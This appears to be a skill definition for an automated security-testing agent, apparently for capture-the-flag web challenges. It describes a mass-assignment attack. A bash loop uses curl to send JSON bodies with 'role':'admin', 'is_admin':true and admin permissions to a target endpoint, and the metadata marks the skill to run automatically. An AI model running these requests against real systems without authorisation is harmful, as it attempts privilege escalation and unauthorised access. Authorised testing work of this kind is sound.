---
id: gap-web-mass-assignment
name: Mass assignment
description: Send extra privileged fields to profile/register/update endpoints.
category: web
triggers: [mass assignment, role, admin, profile]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 82
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-you-should-die-a21f2b]
references: [skill:web-category-overview, skill:challenge-you-should-die-a21f2b]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Mass assignment

## Steps

### 1. Send privileged fields

```bash
for body in '{"username":"u","password":"p","role":"admin"}' \
            '{"email":"u@x","is_admin":true}' \
            '{"name":"u","permissions":["admin"]}'; do
  echo "== $body"
  curl -sS --max-time 10 -X POST -H 'Content-Type: application/json' \
    --data "$body" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

## Expected

The response reflects `role=admin` or grants access to privileged data.
